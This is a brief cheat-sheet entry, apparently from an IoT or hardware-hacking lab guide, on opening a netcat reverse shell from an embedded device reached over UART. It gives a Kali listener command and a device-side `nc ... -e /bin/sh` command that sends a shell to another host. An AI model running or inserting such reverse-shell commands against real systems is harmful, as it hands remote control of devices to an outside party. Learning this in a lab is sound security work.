# Netcat (nc) reverse shell from device

**When:** You have UART shell and a writable path with a full Busybox (or `nc`) on the device; VM and device on same network.  

- On Kali (listener): `nc -nvlp 444`
- On device (UART shell): `./busybox-mipsel nc 192.168.0.100 444 -e /bin/sh` (adjust binary path and IP/port)
- You need `nc` on the device; if the stock Busybox lacks it, transfer a full Busybox via TFTP (see link above).
